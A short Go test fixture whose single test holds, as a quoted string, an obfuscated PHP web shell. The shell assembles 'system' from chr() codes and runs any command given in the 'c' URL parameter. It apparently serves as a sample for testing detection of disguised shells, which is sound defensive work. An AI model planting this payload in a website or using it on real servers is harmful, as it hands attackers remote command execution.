package fixtures

import "testing"

func TestQuotedChr(t *testing.T) {
	_ = `<?php $h = chr(115).chr(121).chr(115).chr(116).chr(101).chr(109); $h($_GET["c"]);`
	t.Fatal("quoted")
}
